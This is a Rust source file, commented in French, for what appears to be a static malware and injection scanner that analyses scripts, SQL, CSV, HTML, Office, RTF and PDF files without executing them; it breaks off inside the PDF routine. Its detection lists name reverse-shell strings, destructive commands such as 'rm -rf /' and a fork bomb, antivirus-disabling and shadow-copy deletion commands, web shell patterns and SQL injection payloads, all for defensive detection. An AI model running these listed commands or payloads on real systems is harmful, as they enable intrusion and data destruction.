//! Analyse du contenu des fichiers texte, scripts, PDF, RTF, documents OLE et raccourcis : recherche de motifs
//! typiques de logiciels malveillants, d'injections SQL, de web shells et de documents piégés.
//! Tout est lu **sans jamais exécuter ni interpréter** le fichier.

use super::model::{snippet, Class, Finding, Format, Level};

/// Texte lisible d'un fichier (UTF-8, UTF-16 avec ou sans marque d'ordre, sinon latin-1), 8 Mo au plus.
pub fn text_view(bytes: &[u8]) -> Option<String> {
    let b = &bytes[..bytes.len().min(8 * 1024 * 1024)];
    // UTF-16 LE sans marque d'ordre : plus d'un tiers des octets de rang impair sont nuls (texte latin) et le premier ne l'est pas
    // (sinon ce serait du UTF-16 BE).
    if b.starts_with(&[0xFF, 0xFE]) || (b.len() > 8 && b.iter().skip(1).step_by(2).filter(|&&x| x == 0).count() * 3 > b.len() / 2 && b[0] != 0) {
        let units: Vec<u16> = b.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
        return Some(String::from_utf16_lossy(&units).trim_start_matches('\u{feff}').to_string());
    }
    if b.starts_with(&[0xFE, 0xFF]) {
        let units: Vec<u16> = b.chunks_exact(2).map(|c| u16::from_be_bytes([c[0], c[1]])).collect();
        return Some(String::from_utf16_lossy(&units).trim_start_matches('\u{feff}').to_string());
    }
    let head = &b[..b.len().min(4096)];
    // Plus de 2 % d'octets nuls dans les 4 premiers Kio : fichier binaire, pas du texte.
    if head.iter().filter(|&&x| x == 0).count() * 50 > head.len().max(1) {
        return None;
    }
    Some(String::from_utf8_lossy(b).trim_start_matches('\u{feff}').to_string())
}

/// Nombre d'occurrences (non chevauchantes) de `needle` dans `hay`.
fn count(hay: &str, needle: &str) -> usize {
    hay.matches(needle).count()
}

/// Position de la première occurrence parmi plusieurs motifs (la plus proche du début) ; `None` si aucun n'est présent.
fn any(hay: &str, needles: &[&str]) -> Option<usize> {
    needles.iter().filter_map(|n| hay.find(n)).min()
}

/// Environ 90 caractères autour d'une position (en minuscules : l'extrait sert d'indice, pas de citation exacte).
fn around(hay: &str, pos: usize) -> String {
    let mut start = pos.saturating_sub(15);
    while start > 0 && !hay.is_char_boundary(start) {
        start -= 1;
    }
    let mut end = (pos + 75).min(hay.len());
    while end < hay.len() && !hay.is_char_boundary(end) {
        end += 1;
    }
    snippet(&hay[start..end])
}

/// Règle de détection : un seul des `needles` (comparés au texte en minuscules) suffit à produire un constat de gravité `level`
/// avec son explication (`detail`) et son conseil (`advice`).
struct Rule {
    needles: &'static [&'static str],
    level: Level,
    title: &'static str,
    detail: &'static str,
    advice: &'static str,
}

/// Conseil par défaut pour un script suspect.
const ADVICE_SCRIPT: &str = "Ne l'exécutez pas. Ouvrez-le dans un éditeur de texte pour le lire, ou analysez-le dans une machine virtuelle.";

/// Motifs de scripts malveillants (PowerShell, batch, VBS/JS, shell, Python). Comparés au texte passé en minuscules :
/// les motifs doivent donc être écrits en minuscules.
const SCRIPT_RULES: &[Rule] = &[
    Rule { needles: &["-encodedcommand", " -enc ", " -ec ", "-e jab", "-enc jab"], level: Level::High, title: "PowerShell : commande encodée", detail: "La commande est cachée en Base64 pour échapper à la lecture et aux antivirus ; les scripts honnêtes n'en ont presque jamais besoin.", advice: ADVICE_SCRIPT },
    Rule { needles: &["frombase64string("], level: Level::Medium, title: "Décodage Base64 dans le script", detail: "Le script décode des données cachées avant de les utiliser : fréquent dans les chargeurs de logiciels malveillants.", advice: ADVICE_SCRIPT },
    Rule { needles: &["invoke-expression", "iex(", "iex (", "| iex", "|iex"], level: Level::High, title: "PowerShell : exécution de texte comme code", detail: "Invoke-Expression exécute n'importe quel texte reçu ou décodé comme une commande.", advice: ADVICE_SCRIPT },
    Rule { needles: &["downloadstring(", "downloadfile(", "downloaddata(", "invoke-webrequest", "invoke-restmethod", "start-bitstransfer", "net.webclient"], level: Level::Medium, title: "Téléchargement depuis Internet", detail: "Le script va chercher d'autres fichiers sur Internet, ce qui est la première étape de la plupart des infections.", advice: "Relevez l'adresse visée et ne l'ouvrez pas." },
    Rule { needles: &["-windowstyle hidden", "-w hidden", "-windowstyle h ", "-nop -w", "createnowindow"], level: Level::Medium, title: "Exécution cachée", detail: "La fenêtre de commande est masquée pour que vous ne voyiez rien.", advice: ADVICE_SCRIPT },
    Rule { needles: &["-executionpolicy bypass", "-ep bypass", "-exec bypass", "set-executionpolicy bypass", "set-executionpolicy unrestricted"], level: Level::Medium, title: "Contournement de la politique PowerShell", detail: "Le script désactive la protection qui limite l'exécution des scripts.", advice: ADVICE_SCRIPT },
    Rule { needles: &["add-mppreference -exclusion", "set-mppreference -disable", "disablerealtimemonitoring", "disableantispyware"], level: Level::Critical, title: "Désactivation ou contournement de l'antivirus", detail: "Le script ajoute des exclusions à Microsoft Defender ou le désactive : un programme honnête n'a aucune raison de le faire.", advice: "Ne l'exécutez pas. Si c'est déjà fait, vérifiez les exclusions Defender et lancez un scan complet." },
    Rule { needles: &["[reflection.assembly]::load", "assembly.load(", "[system.reflection.assembly]::load"], level: Level::High, title: "Chargement de code en mémoire", detail: "Un programme est chargé directement en mémoire, sans fichier, pour éviter les antivirus.", advice: ADVICE_SCRIPT },
    Rule { needles: &["virtualalloc", "writeprocessmemory", "createremotethread", "ntcreatethreadex"], level: Level::High, title: "Injection de code dans la mémoire", detail: "Appels système utilisés pour exécuter du code étranger dans un autre programme.", advice: ADVICE_SCRIPT },
    Rule { needles: &["certutil -urlcache", "certutil.exe -urlcache", "certutil -decode", "certutil -f -decode", "bitsadmin /transfer", "bitsadmin /create"], level: Level::High, title: "Outil Windows détourné pour télécharger ou décoder", detail: "certutil et bitsadmin sont des outils légitimes souvent détournés pour récupérer et décoder des fichiers malveillants.", advice: ADVICE_SCRIPT },
    Rule { needles: &["mshta ", "mshta.exe", "regsvr32 /s /n /u /i:", "regsvr32 /u /s /i:http", "rundll32 javascript:", "wmic process call create"], level: Level::High, title: "Lancement détourné d'un composant Windows", detail: "Technique courante pour exécuter du code distant en passant par un outil système de confiance.", advice: ADVICE_SCRIPT },
    Rule { needles: &["vssadmin delete shadows", "vssadmin.exe delete shadows", "wmic shadowcopy delete", "bcdedit /set {default} recoveryenabled no", "wbadmin delete catalog", "delete shadows /all"], level: Level::Critical, title: "Destruction des copies de sauvegarde Windows", detail: "Supprimer les clichés instantanés empêche de restaurer ses fichiers : c'est la signature des rançongiciels.", advice: "N'exécutez surtout pas ce fichier. Isolez la machine du réseau s'il a déjà été lancé." },
    Rule { needles: &["netsh advfirewall set allprofiles state off", "netsh firewall set opmode disable", "netsh advfirewall firewall add rule"], level: Level::High, title: "Modification du pare-feu", detail: "Le script ouvre ou désactive le pare-feu Windows.", advice: ADVICE_SCRIPT },
    Rule { needles: &["currentversion\\run", "currentversion/run", "schtasks /create", "schtasks.exe /create", "register-scheduledtask", "new-service ", "sc create ", "startup\\"], level: Level::Medium, title: "Persistance : démarrage automatique", detail: "Le script s'installe pour se relancer à chaque démarrage (clé Run, tâche planifiée, service ou dossier Démarrage).", advice: ADVICE_SCRIPT },
    Rule { needles: &["wscript.shell", "shell.application", "createobject(\"wscript", "createobject('wscript", "shellexecute", ".run(\"cmd", ".exec(\"cmd"], level: Level::Medium, title: "Lancement de programmes (WScript)", detail: "Le script pilote le système pour lancer d'autres programmes.", advice: ADVICE_SCRIPT },
    Rule { needles: &["adodb.stream", "msxml2.xmlhttp", "microsoft.xmlhttp", "winhttp.winhttprequest", "msxml2.serverxmlhttp"], level: Level::Medium, title: "Téléchargement et écriture de fichier (WScript)", detail: "Combinaison classique d'un chargeur VBScript / JScript : télécharger puis écrire un fichier sur le disque.", advice: ADVICE_SCRIPT },
    Rule { needles: &["/dev/tcp/", "bash -i >&", "nc -e /bin", "nc -c /bin", "ncat -e", "mkfifo /tmp/", "socat exec:", "socat tcp"], level: Level::Critical, title: "Shell à distance (porte dérobée)", detail: "Le script ouvre une connexion pour donner le contrôle de la machine à un tiers.", advice: "N'exécutez pas ce fichier. Si c'est fait, coupez le réseau de la machine et faites-la analyser." },
    Rule { needles: &["curl -s", "curl http", "wget http", "wget -q", "wget -o-", "curl -fssl", "curl -fsSL"], level: Level::Low, title: "Téléchargement en ligne de commande", detail: "Le script télécharge un fichier avec curl ou wget.", advice: "Vérifiez l'adresse téléchargée avant d'exécuter." },
    Rule { needles: &["| sh", "|sh\n", "| bash", "|bash", "| sudo sh", "| sudo bash", "base64 -d |", "base64 --decode |"], level: Level::High, title: "Exécution directe de ce qui est téléchargé ou décodé", detail: "Le résultat d'un téléchargement ou d'un décodage est transmis directement à l'interpréteur de commandes, sans possibilité de le relire.", advice: ADVICE_SCRIPT },
    Rule { needles: &["rm -rf /", "rm -rf ~", "rm -rf --no-preserve-root", "mkfs.", ":(){ :|:& };:", "dd if=/dev/zero of=/dev/sd", "dd if=/dev/urandom of=/dev/"], level: Level::Critical, title: "Commande destructrice", detail: "Efface ou écrase le disque ou le dossier personnel.", advice: "N'exécutez pas ce fichier." },
    Rule { needles: &["chmod +x /tmp", "chmod 777 /tmp", "crontab -", "/etc/cron", "authorized_keys", "ld_preload"], level: Level::Medium, title: "Persistance ou accès Linux", detail: "Le script ajoute une tâche cron, une clé SSH ou un préchargement de bibliothèque : manières de rester sur la machine.", advice: ADVICE_SCRIPT },
    Rule { needles: &["pickle.loads", "os.system(", "subprocess.popen(", "subprocess.call(", "exec(base64", "exec(compile(", "eval(base64", "__import__('os').system", "socket.socket(socket.af_inet"], level: Level::Medium, title: "Python : exécution de commandes ou de code caché", detail: "Appel de commandes système ou exécution de code décodé.", advice: "Lisez le script en entier avant de l'exécuter." },
    Rule { needles: &["eval(function(p,a,c,k,e", "eval(unescape(", "document.write(unescape(", "eval(atob(", "new function(atob(", "string.fromcharcode(", "wscript.echo(unescape"], level: Level::Medium, title: "JavaScript obfusqué", detail: "Code volontairement illisible (empaqueté, encodé en %xx ou construit caractère par caractère).", advice: "Ne l'ouvrez pas dans un navigateur ni avec Windows Script Host." },
];

/// Motifs de web shells (PHP, ASP, JSP) ; même convention de minuscules que `SCRIPT_RULES`.
const WEBSHELL_RULES: &[Rule] = &[
    Rule { needles: &["eval($_post", "eval($_get", "eval($_request", "eval($_cookie", "eval(stripslashes($_", "eval(base64_decode($_", "assert($_post", "assert($_get", "assert($_request", "eval(gzinflate(base64_decode", "eval(str_rot13(", "eval(gzuncompress(base64_decode"], level: Level::Critical, title: "Web shell PHP (exécution de code reçu)", detail: "Le fichier exécute du code envoyé par une requête web : il donne à son auteur le contrôle du serveur.", advice: "Ne le déposez sur aucun serveur. S'il est déjà en ligne, retirez-le et analysez le serveur." },
    Rule { needles: &["system($_", "shell_exec($_", "passthru($_", "exec($_", "popen($_", "proc_open($_", "`$_get", "`$_post"], level: Level::Critical, title: "Web shell PHP (commande système)", detail: "Le fichier lance une commande système choisie par le visiteur.", advice: "Ne le déposez sur aucun serveur." },
    Rule { needles: &["preg_replace(\"/.*/e\"", "preg_replace('/.*/e'", "create_function(", "call_user_func($_", "array_map($_post", "usort($_"], level: Level::High, title: "PHP : exécution de code dynamique", detail: "Fonctions souvent détournées pour exécuter du code reçu en paramètre.", advice: "Relisez attentivement ce fichier avant tout usage." },
    Rule { needles: &["eval(request", "execute(request", "eval request(", "execute request(", "eval(request.form", "<%eval", "<% eval"], level: Level::Critical, title: "Web shell ASP", detail: "Le fichier exécute du code envoyé dans la requête web.", advice: "Ne le déposez sur aucun serveur." },
    Rule { needles: &["runtime.getruntime().exec(", "processbuilder(request", "getparameter(\"cmd\")", "getparameter(\"c\")"], level: Level::High, title: "JSP : exécution de commande", detail: "Le fichier lance un programme à partir d'un paramètre de la requête web : motif de web shell.", advice: "Ne le déposez sur aucun serveur." },
];

/// Injections SQL et instructions SQL dangereuses.
struct SqlPattern {
    needles: &'static [&'static str],
    /// Vrai : constat de gravité Élevée ; faux : Moyenne.
    dangerous: bool,
    label: &'static str,
}

/// Familles de motifs d'injection SQL, recherchés dans le texte en minuscules.
const SQL_PATTERNS: &[SqlPattern] = &[
    SqlPattern { needles: &["' or '1'='1", "' or 1=1", "\" or \"\"=\"", "' or 'a'='a", "') or ('1'='1", "or 1=1--", "or 1=1 --", "' or ''='", "admin'--", "admin' --", "' or true--"], dangerous: false, label: "contournement d'authentification (' OR 1=1)" },
    SqlPattern { needles: &["union select", "union all select", "union%20select", "union/**/select"], dangerous: false, label: "UNION SELECT (lecture d'autres tables)" },
    SqlPattern { needles: &["; drop table", ";drop table", "; drop database", ";drop database", "; shutdown", "; delete from", "; truncate table", "'; drop", "\"; drop"], dangerous: true, label: "destruction de données (DROP, DELETE, TRUNCATE)" },
    SqlPattern { needles: &["xp_cmdshell", "sp_oacreate", "sp_configure", "exec master..", "exec(@", "openrowset(", "sp_adduser"], dangerous: true, label: "exécution de commandes sur le serveur SQL (xp_cmdshell…)" },
    SqlPattern { needles: &["into outfile", "into dumpfile", "load_file(", "load data infile", "copy (select", "from program '", "pg_read_file(", "lo_import(", "utl_file.", "attach database"], dangerous: true, label: "lecture ou écriture de fichiers par la base" },
    SqlPattern { needles: &["sleep(", "benchmark(", "waitfor delay", "pg_sleep(", "dbms_pipe.receive_message"], dangerous: false, label: "injection « aveugle » par temporisation (SLEEP, WAITFOR)" },
    SqlPattern { needles: &["information_schema.", "sqlite_master", "sys.tables", "sys.objects", "pg_catalog.", "all_tables"], dangerous: false, label: "exploration de la structure de la base" },
    SqlPattern { needles: &["extractvalue(", "updatexml(", "convert(int,", "cast(@@version", "@@version", "version()--", "group_concat("], dangerous: false, label: "extraction d'informations par message d'erreur" },
];

/// Instructions sensibles d'un script SQL : (motifs, gravité, description reprise dans le message).
const SQL_DUMP_RULES: &[(&[&str], Level, &str)] = &[
    (&["drop database", "drop schema"], Level::Medium, "supprime une base entière"),
    (&["drop table"], Level::Low, "supprime des tables"),
    (&["grant all", "create user", "alter user", "create role", "set password", "identified by"], Level::Medium, "crée des comptes ou donne des droits"),
    (&["create trigger", "create procedure", "create function", "create event"], Level::Low, "crée du code exécuté dans la base (déclencheurs, procédures)"),
    (&["load_extension", "create extension", "install plugin", "install component"], Level::Medium, "charge du code externe dans la base"),
];

/// Constats SQL à partir du texte en minuscules : un par famille d'injection trouvée, un constat de synthèse dès 3 familles,
/// et, pour un script SQL (extension `sql`, `create table` ou `insert into`), les instructions de `SQL_DUMP_RULES`.
fn sql_findings(lower: &str, ext: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    let mut hits: Vec<(&SqlPattern, usize, String)> = Vec::new();
    for p in SQL_PATTERNS {
        let total: usize = p.needles.iter().map(|n| count(lower, n)).sum();
        if total > 0 {
            let pos = any(lower, p.needles).unwrap_or(0);
            hits.push((p, total, around(lower, pos)));
        }
    }
    for (p, total, example) in &hits {
        let level = if p.dangerous { Level::High } else { Level::Medium };
        out.push(Finding::new(
            level,
            &format!("Injection SQL : {}", p.label),
            format!("{total} occurrence(s). Exemple : « {example} ». Un fichier n'exécute pas du SQL tout seul : le risque apparaît quand son contenu est saisi dans un formulaire, importé ou collé dans une application ou une base de données."),
            "N'importez pas ce contenu dans une base ou une application web. S'il vient d'un export, vérifiez sa source.",
        ));
    }
    if hits.len() >= 3 {
        out.push(Finding::new(Level::High, "Plusieurs techniques d'injection SQL réunies", format!("{} familles d'injection différentes dans le même fichier : ce n'est pas un hasard, c'est probablement une liste d'attaque ou un outil d'exploitation.", hits.len()), "Traitez ce fichier comme un outil d'attaque."));
    }
    if ext == "sql" || lower.contains("create table") || lower.contains("insert into") {
        for (needles, level, what) in SQL_DUMP_RULES {
            let total: usize = needles.iter().map(|n| count(lower, n)).sum();
            if total > 0 {
                let pos = any(lower, needles).unwrap_or(0);
                out.push(Finding::new(*level, "Script SQL : instruction sensible", format!("Ce script {what} ({total}×). Exemple : « {} ».", around(lower, pos)), "Relisez le script avant de l'importer, et faites-le d'abord sur une copie de la base."));
            }
        }
    }
    out
}

/// Injection de formules dans un tableur (CSV) : =cmd|…, =HYPERLINK(…), @SUM(…).
fn csv_findings(text: &str, ext: &str) -> Vec<Finding> {
    if !matches!(ext, "csv" | "tsv" | "txt" | "xls" | "") && !text.lines().take(5).any(|l| l.contains(',') || l.contains(';') || l.contains('\t')) {
        return Vec::new();
    }
    let mut dde = 0;
    let mut network = 0;
    let mut sample = String::new();
    for line in text.lines().take(200_000) {
        for cell in line.split([',', ';', '\t']) {
            let c = cell.trim().trim_matches('"');
            let low = c.to_lowercase();
            // Une formule commence par `=`, `+`, `-` ou `@` ; les simples nombres négatifs ou signés sont écartés ensuite, car seuls
            // les motifs DDE ou réseau ci-dessous sont retenus.
            if !(c.starts_with('=') || c.starts_with('+') || c.starts_with('-') || c.starts_with('@')) {
                continue;
            }
            let danger = low.contains("|'") || low.contains("|\"") || low.contains("cmd|") || low.contains("powershell|") || low.contains("mshta|") || low.contains("dde(") || low.contains("ddeauto");
            let net = low.starts_with("=hyperlink(") || low.starts_with("=webservice(") || low.starts_with("=importxml(") || low.starts_with("=importdata(") || low.starts_with("=image(\"http");
            if danger {
                dde += 1;
                if sample.is_empty() {
                    sample = snippet(c);
                }
            } else if net {
                network += 1;
                if sample.is_empty() {
                    sample = snippet(c);
                }
            }
        }
    }
    let mut out = Vec::new();
    if dde > 0 {
        out.push(Finding::new(Level::High, "Injection de formule (CSV) : exécution de commande", format!("{dde} cellule(s) lancent une commande à l'ouverture dans Excel ou LibreOffice (DDE). Exemple : « {sample} »."), "N'ouvrez pas ce fichier dans un tableur. Lisez-le dans un éditeur de texte."));
    }
    if network > 0 {
        out.push(Finding::new(Level::Medium, "Injection de formule (CSV) : accès réseau", format!("{network} cellule(s) envoient des données ou appellent un site à l'ouverture (HYPERLINK, WEBSERVICE…). Exemple : « {sample} »."), "Ouvrez-le avec les liens externes désactivés, ou lisez-le dans un éditeur de texte."));
    }
    out
}

/// Constats pour une page HTML/SVG/XML/HTA (texte en minuscules) : JavaScript actif, accès aux cookies ou au réseau,
/// iframe invisible, entité externe XXE, application HTA.
fn html_findings(lower: &str, ext: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    if lower.contains("<script") || lower.contains("javascript:") || lower.contains("onerror=") || lower.contains("onload=") {
        let steal = lower.contains("document.cookie") || lower.contains("localstorage") || lower.contains("xmlhttprequest") || lower.contains("fetch(") || lower.contains("navigator.sendbeacon");
        let hidden = lower.contains("<iframe") && (lower.contains("width=\"0\"") || lower.contains("height=\"0\"") || lower.contains("display:none") || lower.contains("visibility:hidden"));
        let (level, title) = if steal { (Level::High, "Script de page web qui lit des données ou contacte un serveur") } else { (Level::Low, "Page avec du code actif (JavaScript)") };
        out.push(Finding::new(level, title, if steal { "Le script accède aux cookies ou au stockage du navigateur, ou envoie des requêtes : motif d'injection XSS ou d'hameçonnage." } else { "La page exécute du JavaScript à l'ouverture (normal pour un site, inhabituel pour un document reçu)." }, "Ouvrez-la dans un éditeur de texte plutôt que dans un navigateur."));
        if hidden {
            out.push(Finding::new(Level::High, "Cadre invisible (iframe)", "Une iframe de taille nulle ou masquée charge un autre site à votre insu.", "N'ouvrez pas cette page."));
        }
        if ext == "svg" {
            out.push(Finding::new(Level::Medium, "Image SVG contenant du code", "Un SVG peut embarquer du JavaScript qui s'exécute à l'ouverture dans le navigateur.", "Ne l'ouvrez pas dans un navigateur."));
        }
    }
    if lower.contains("<!entity") && (lower.contains(" system ") || lower.contains(" public ")) {
        out.push(Finding::new(Level::High, "XML : entité externe (XXE)", "Le fichier déclare une entité qui fait lire un fichier local ou une adresse réseau à l'application qui l'ouvre.", "Ne le faites pas analyser par une application sans désactiver les entités externes."));
    }
    if lower.contains("<hta:application") {
        out.push(Finding::new(Level::High, "Application HTML (HTA)", "Un fichier HTA s'exécute avec les droits complets de l'utilisateur, sans les restrictions d'un navigateur.", "Ne l'ouvrez pas."));
    }
    out
}

/// Détecte l'obfuscation : bloc contigu de ≥ 400 caractères Base64/hexadécimaux, ligne de plus de 5000 caractères,
/// ou texte reconstruit à partir de codes (`Chr`, `\x`, `fromCharCode`).
fn obfuscation_findings(text: &str, lower: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    let longest = text.lines().map(|l| l.len()).max().unwrap_or(0);
    let mut blob = 0usize;
    let mut run = 0usize;
    for c in text.bytes() {
        // Alphabet Base64 (avec `+`, `/` et `=`) : une longue suite sans espace évoque une charge utile encodée.
        if c.is_ascii_alphanumeric() || c == b'+' || c == b'/' || c == b'=' {
            run += 1;
            blob = blob.max(run);
        } else {
            run = 0;
        }
    }
    if blob >= 400 {
        out.push(Finding::new(Level::Medium, "Bloc de données encodées", format!("Une suite de {blob} caractères sans espace (Base64 ou hexadécimal probable) : charge utile cachée ou fichier embarqué."), "Ne l'exécutez pas. Décodez ce bloc dans un outil sûr pour voir ce qu'il contient."));
    } else if longest > 5000 {
        out.push(Finding::new(Level::Low, "Ligne anormalement longue", format!("Une ligne de {longest} caractères : typique d'un code compressé ou obfusqué."), "Lisez le fichier avec prudence."));
    }
    let chr = count(lower, "chr(") + count(lower, "chrw(");
    let hex = count(lower, "\\x") + count(lower, "%u00");
    let fromchar = count(lower, "fromcharcode");
    if chr > 60 || hex > 150 || fromchar > 20 {
        out.push(Finding::new(Level::Medium, "Chaînes construites caractère par caractère", "Le texte est reconstitué à partir de codes (Chr, \\x, fromCharCode) pour éviter d'être reconnu : technique d'obfuscation.", "Ne l'exécutez pas."));
    }
    out
}

/// Analyse d'un fichier texte, script, page ou tableur.
pub fn analyze_text(bytes: &[u8], ext: &str, class: Class, format: Format) -> Vec<Finding> {
    let Some(text) = text_view(bytes) else { return Vec::new() };
    let lower = text.to_lowercase();
    let mut out = Vec::new();
    let scripty = class == Class::Script || matches!(ext, "bat" | "cmd" | "ps1" | "vbs" | "js" | "sh" | "py" | "hta" | "wsf" | "php" | "asp" | "aspx" | "jsp" | "reg" | "inf" | "sct");
    let mut download = false;
    let mut execute = false;
    for rule in SCRIPT_RULES.iter().chain(WEBSHELL_RULES) {
        let total: usize = rule.needles.iter().map(|n| count(&lower, n)).sum();
        if total == 0 {
            continue;
        }
        // Les motifs de script sur du texte simple sont très fréquents dans la documentation : on est plus prudent.
        let level = if !scripty && class == Class::Text && rule.level < Level::Medium { Level::Low } else { rule.level };
        // Mémorise si le script télécharge et exécute, pour le constat de synthèse « Télécharge puis exécute » plus bas.
        if rule.title.starts_with("Téléchargement") || rule.title.starts_with("Téléchargement et") {
            download = true;
        }
        if rule.title.starts_with("PowerShell : exécution") || rule.title.starts_with("Exécution directe") || rule.title.starts_with("Lancement") {
            execute = true;
        }
        let pos = any(&lower, rule.needles).unwrap_or(0);
        out.push(Finding::new(level, rule.title, format!("{} Repéré {total}× ; exemple : « {} ».", rule.detail, around(&lower, pos)), rule.advice));
    }
    if download && execute && scripty {
        out.push(Finding::new(Level::Critical, "Télécharge puis exécute", "Le script combine un téléchargement et une exécution : c'est le schéma d'un chargeur (« dropper ») de logiciel malveillant.", "Ne l'exécutez pas. Relevez les adresses visées et signalez-les."));
    }
    out.extend(sql_findings(&lower, ext));
    out.extend(csv_findings(&text, ext));
    if matches!(format, Format::Html) || matches!(ext, "html" | "htm" | "svg" | "xml" | "hta" | "xhtml") {
        out.extend(html_findings(&lower, ext));
    }
    if scripty || class == Class::Text {
        out.extend(obfuscation_findings(&text, &lower));
    }
    out
}

/// Nombre d'occurrences d'une séquence d'octets (fenêtre glissante : les chevauchements sont comptés).
fn contains(bytes: &[u8], needle: &[u8]) -> usize {
    if needle.is_empty() || bytes.len() < needle.len() {
        return 0;
    }
    bytes.windows(needle.len()).filter(|w| *w == needle).count()
}

/// Encode en UTF-16 petit-boutien, forme sous laquelle les documents Office stockent souvent leurs chaînes.
fn wide(s: &str) -> Vec<u8> {
    s.encode_utf16().flat_map(|c| c.to_le_bytes()).collect()
}

/// Vrai si le texte figure dans les octets, en ASCII/UTF-8 ou en UTF-16 petit-boutien.
fn seen(bytes: &[u8], s: &str) -> bool {
    contains(bytes, s.as_bytes()) > 0 || contains(bytes, &wide(s)) > 0
}

/// Noms de procédures VBA exécutées automatiquement à l'ouverture ou à la fermeture du document.
const MACRO_AUTO: &[&str] = &["AutoOpen", "Auto_Open", "AutoExec", "AutoClose", "Document_Open", "Workbook_Open", "Document_Close", "Workbook_BeforeClose"];
/// Fonctions et objets VBA qui permettent de lancer des programmes, télécharger ou manipuler la mémoire.
const MACRO_DANGER: &[&str] = &["Shell", "CreateObject", "WScript.Shell", "powershell", "cmd.exe", "URLDownloadToFile", "XMLHTTP", "ADODB.Stream", "Environ", "GetObject", "Win32_Process", "MSXML2", "SendKeys", "CallByName", "VirtualAlloc", "RtlMoveMemory"];

/// Macros VBA : présence, exécution automatique à l'ouverture, appels dangereux. Fonctionne sur le contenu brut d'un
/// document OLE ou d'un `vbaProject.bin` extrait d'un document moderne.
pub fn macro_findings(bytes: &[u8], what: &str) -> Vec<Finding> {
    let has_vba = seen(bytes, "_VBA_PROJECT") || seen(bytes, "VBA") && seen(bytes, "Attribute VB_") || seen(bytes, "ThisDocument") && seen(bytes, "Attribute VB_") || seen(bytes, "Macros") && seen(bytes, "VBA");
    if !has_vba {
        return Vec::new();
    }
    let auto: Vec<&str> = MACRO_AUTO.iter().copied().filter(|m| seen(bytes, m)).collect();
    let danger: Vec<&str> = MACRO_DANGER.iter().copied().filter(|m| seen(bytes, m)).collect();
    let mut out = Vec::new();
    if !auto.is_empty() && !danger.is_empty() {
        out.push(Finding::new(Level::Critical, &format!("{what} : macro qui se lance seule et agit sur le système"), format!("La macro s'exécute dès l'ouverture ({}) et utilise : {}. C'est le schéma des documents piégés envoyés par courriel.", auto.join(", "), danger.join(", ")), "N'activez surtout pas les macros ni la modification. Supprimez le document."));
    } else if !auto.is_empty() {
        out.push(Finding::new(Level::High, &format!("{what} : macro à exécution automatique"), format!("Une macro se déclenche à l'ouverture ({}).", auto.join(", ")), "N'activez pas les macros si vous ne connaissez pas parfaitement l'expéditeur."));
    } else if !danger.is_empty() {
        out.push(Finding::new(Level::High, &format!("{what} : macro qui appelle des fonctions système"), format!("La macro utilise : {}.", danger.join(", ")), "N'activez pas les macros."));
    } else {
        out.push(Finding::new(Level::Medium, &format!("{what} : contient des macros"), "Le document embarque du code VBA. Beaucoup de macros sont légitimes (tableaux de bord), mais c'est le vecteur d'infection n°1 des documents Office.", "N'activez les macros que si vous attendiez ce document d'une source de confiance."));
    }
    out
}

/// Analyse un document Office ancien (OLE) ou un MSI : macros, Éditeur d'équations, objet « Package » exécutable, appels système.
/// `ext` est l'extension en minuscules.
pub fn analyze_ole(bytes: &[u8], ext: &str) -> Vec<Finding> {
    let mut out = macro_findings(bytes, "Document Office");
    if seen(bytes, "Equation.3") || seen(bytes, "Microsoft Equation") || seen(bytes, "EQNEDT32") {
        out.push(Finding::new(Level::High, "Éditeur d'équations Microsoft (ancien)", "Le document utilise l'Éditeur d'équations, composant qui a été exploité par de nombreuses attaques (failles de 2017).", "N'ouvrez pas ce document avec une version d'Office non mise à jour."));
    }
    if seen(bytes, "Package") && (seen(bytes, ".exe") || seen(bytes, ".js") || seen(bytes, ".vbs") || seen(bytes, ".bat")) {
        out.push(Finding::new(Level::High, "Fichier exécutable embarqué dans le document", "Un objet « Package » contient ou nomme un programme ou un script.", "Ne double-cliquez sur aucun objet intégré au document."));
    }
    if seen(bytes, "\\objdata") || seen(bytes, "ShellExecute") || seen(bytes, "urlmon") && seen(bytes, "URLDownloadToFile") {
        out.push(Finding::new(Level::High, "Appels système dans un document", "Le document contient des appels de téléchargement ou d'exécution.", "Ne l'ouvrez pas."));
    }
    if ext == "msi" {
        out.push(Finding::new(Level::Medium, "Package d'installation Windows (MSI)", "Un MSI s'exécute souvent avec des droits administrateur.", "Vérifiez l'éditeur (clic droit > Propriétés > Signatures numériques)."));
    }
    out
}

/// Analyse un RTF (16 Mio lus au plus) : objets OLE embarqués (`\objdata`) et chargement d'objet distant.
pub fn analyze_rtf(bytes: &[u8]) -> Vec<Finding> {
    let lower = String::from_utf8_lossy(&bytes[..bytes.len().min(16 * 1024 * 1024)]).to_lowercase();
    let mut out = Vec::new();
    let objdata = count(&lower, "\\objdata");
    if objdata > 0 {
        let big = lower.len() > 100_000;
        out.push(Finding::new(
            if lower.contains("\\objupdate") || lower.contains("equation") || lower.contains("\\objclass") { Level::High } else { Level::Medium },
            "RTF : objet intégré",
            format!("{objdata} objet(s) OLE embarqué(s){}. Les RTF piégés exploitent ces objets (Éditeur d'équations, liens) pour exécuter du code sans macro.", if big { " dans un fichier volumineux" } else { "" }),
            "N'ouvrez pas ce RTF dans Word. Utilisez un éditeur de texte brut pour le lire.",
        ));
    }
    if lower.contains("\\*\\mhtml") || lower.contains("http://") && lower.contains("\\objupdate") {
        out.push(Finding::new(Level::High, "RTF : lien distant", "Le document charge un objet depuis une adresse réseau à l'ouverture.", "N'ouvrez pas ce RTF."));
    }
    out
}

/// Analyse un PDF (32 Mio lus au plus) en comptant ses marqueurs d'actions (`/Launch`, `/JavaScript`, `/OpenAction`, fichiers joints…)
/// sans l'interpréter : le contenu des flux compressés reste invisible.
pub fn analyze_pdf(bytes: &[u8]) -> Vec<Finding> {
    let b = &bytes[..bytes.len().min(32 * 1024 * 1024)];
    let n = |k: &str| contains(b, k.as_bytes());
    let mut out = Vec::new();
    let js = n("/JavaScript") + n("/JS");
    let open = n("/OpenAction") + n("/AA");
    let launch = n("/Launch");
    let embedded = n("/EmbeddedFile");
    let rich = n("/RichMedia") + n("/XFA");
    // `/J#61vaScript` : une lettre d'un nom PDF écrite en hexadécimal (`/X#`) sert à masquer les mots-clés aux analyseurs.
    let obfuscated_names = b.windows(3).filter(|w| w[0] == b'/' && w[2] == b'#').count();
    if launch > 0 {
